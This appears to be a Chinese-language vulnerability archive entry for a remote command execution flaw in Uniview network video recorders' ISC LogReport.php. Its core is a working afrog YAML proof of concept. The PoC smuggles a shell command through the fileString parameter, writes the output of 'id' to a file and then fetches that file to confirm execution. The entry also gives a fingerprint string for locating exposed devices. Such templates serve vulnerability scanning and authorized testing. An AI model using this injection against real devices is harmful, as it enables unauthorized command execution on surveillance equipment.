---
title: 'uniview-isc-logreport-php-rce: 浙江宇视科技 网络视频录像机 ISC LogReport.php 远程命令执行漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 浙江宇视科技 网络视频录像机
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/uniview-isc-logreport-php-rce.yaml
biupoc_url: https://poc.biu.life/ti/PHx5Jfhgq0KlpeIGJUHUoyVhZw7SWfe8rI-3UwAh6WZkfpFJLdQLndlXZ8LM0hyzuHEbgfaaRaXijPYjbjKiO39bw_kcR_CzbfTaOkH2_CtITwsrnly_aHhyB2_yytfT0WTlOFTyGm5OhCwbnBAqwc3E2g-11E61v3a6v2ZcwvPS7TYPS2JC-Bo1wQ
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E6%B5%99%E6%B1%9F%E5%AE%87%E8%A7%86%E7%A7%91%E6%8A%80-%E7%BD%91%E7%BB%9C%E8%A7%86%E9%A2%91%E5%BD%95%E5%83%8F%E6%9C%BA-ISC-LogReport.php-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%B5%99%E6%B1%9F%E5%AE%87%E8%A7%86/%E6%B5%99%E6%B1%9F%E5%AE%87%E8%A7%86isc%E7%BD%91%E7%BB%9C%E8%A7%86%E9%A2%91%E5%BD%95%E5%83%8F%E6%9C%BALogReport.php%E5%AD%98%E5%9C%A8%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/zero1/article/details/151161623
- https://www.saury.net/1795.html
- https://blog.csdn.net/jjjj1029056414/article/details/134931658
- https://github.com/emadshanab/goby-poc/blob/main/UNV-ip-camera-RCE-(CNVD-2020-31565).json
- https://www.cnblogs.com/charon1937/p/14076959.html
- https://stack.chaitin.com/poc/detail/525
- https://cn-sec.com/archives/2290756.html
- https://peiqi.wgpsec.org/wiki/iot/%E5%AE%87%E8%A7%86%E7%A7%91%E6%8A%80/%E6%B5%99%E6%B1%9F%E5%AE%87%E8%A7%86%E7%A7%91%E6%8A%80%20%E7%BD%91%E7%BB%9C%E8%A7%86%E9%A2%91%E5%BD%95%E5%83%8F%E6%9C%BA%20ISC%20LogReport.php%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.html
- https://cn-sec.com/archives/2287587.html
- https://github.com/jjjj1029056414/selfpoc/blob/main/yushi-isc-logreport-rce.py
- https://blog.csdn.net/ansible6ops/article/details/153771044
---

# uniview-isc-logreport-php-rce: 浙江宇视科技 网络视频录像机 ISC LogReport.php 远程命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/PHx5Jfhgq0KlpeIGJUHUoyVhZw7SWfe8rI-3UwAh6WZkfpFJLdQLndlXZ8LM0hyzuHEbgfaaRaXijPYjbjKiO39bw_kcR_CzbfTaOkH2_CtITwsrnly_aHhyB2_yytfT0WTlOFTyGm5OhCwbnBAqwc3E2g-11E61v3a6v2ZcwvPS7TYPS2JC-Bo1wQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：浙江宇视科技 网络视频录像机
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

浙江宇视科技 网络视频录像机 ISC /Interface/LogReport/LogReport.php 页面，fileString 参数过滤不严格，导致攻击者可执行任意命令app="uniview-ISC"

## PoC

```yaml
id: uniview-isc-logreport-php-rce

info:
  name: 浙江宇视科技 网络视频录像机 ISC LogReport.php 远程命令执行漏洞
  author: zan8in
  severity: critical
  description: |
    浙江宇视科技 网络视频录像机 ISC /Interface/LogReport/LogReport.php 页面，fileString 参数过滤不严格，导致攻击者可执行任意命令
    app="uniview-ISC"
  reference:
    - http://wiki.peiqi.tech/wiki/iot/%E5%AE%87%E8%A7%86%E7%A7%91%E6%8A%80/%E6%B5%99%E6%B1%9F%E5%AE%87%E8%A7%86%E7%A7%91%E6%8A%80%20%E7%BD%91%E7%BB%9C%E8%A7%86%E9%A2%91%E5%BD%95%E5%83%8F%E6%9C%BA%20ISC%20LogReport.php%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.html

set:
  randstr: randomLowercase(22)
rules:
  r0:
    request:
      method: GET
      path: /Interface/LogReport/LogReport.php?action=execUpdate&fileString=x;id>{{randstr}}.txt
    expression: response.status == 200
  r1:
    request:
      method: GET
      path: /Interface/LogReport/{{randstr}}.txt
    expression: response.status == 200 &&  "((u|g)id|groups)=[0-9]{1,4}\\([a-z0-9]+\\)".bmatches(response.body)
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_uniview-isc-logreport-php-rce-浙江宇视科技-网络视频录像机-isc-logreport-php-远程命令执行漏洞.yaml`](../../pocs/2025/2025_uniview-isc-logreport-php-rce-浙江宇视科技-网络视频录像机-isc-logreport-php-远程命令执行漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/uniview-isc-logreport-php-rce.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E6%B5%99%E6%B1%9F%E5%AE%87%E8%A7%86%E7%A7%91%E6%8A%80-%E7%BD%91%E7%BB%9C%E8%A7%86%E9%A2%91%E5%BD%95%E5%83%8F%E6%9C%BA-ISC-LogReport.php-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%B5%99%E6%B1%9F%E5%AE%87%E8%A7%86/%E6%B5%99%E6%B1%9F%E5%AE%87%E8%A7%86isc%E7%BD%91%E7%BB%9C%E8%A7%86%E9%A2%91%E5%BD%95%E5%83%8F%E6%9C%BALogReport.php%E5%AD%98%E5%9C%A8%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/zero1/article/details/151161623
- https://www.saury.net/1795.html
- https://blog.csdn.net/jjjj1029056414/article/details/134931658
- https://github.com/emadshanab/goby-poc/blob/main/UNV-ip-camera-RCE-(CNVD-2020-31565).json
- https://www.cnblogs.com/charon1937/p/14076959.html
- https://stack.chaitin.com/poc/detail/525
- https://cn-sec.com/archives/2290756.html
- https://peiqi.wgpsec.org/wiki/iot/%E5%AE%87%E8%A7%86%E7%A7%91%E6%8A%80/%E6%B5%99%E6%B1%9F%E5%AE%87%E8%A7%86%E7%A7%91%E6%8A%80%20%E7%BD%91%E7%BB%9C%E8%A7%86%E9%A2%91%E5%BD%95%E5%83%8F%E6%9C%BA%20ISC%20LogReport.php%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.html
- https://cn-sec.com/archives/2287587.html
- https://github.com/jjjj1029056414/selfpoc/blob/main/yushi-isc-logreport-rce.py
- https://blog.csdn.net/ansible6ops/article/details/153771044
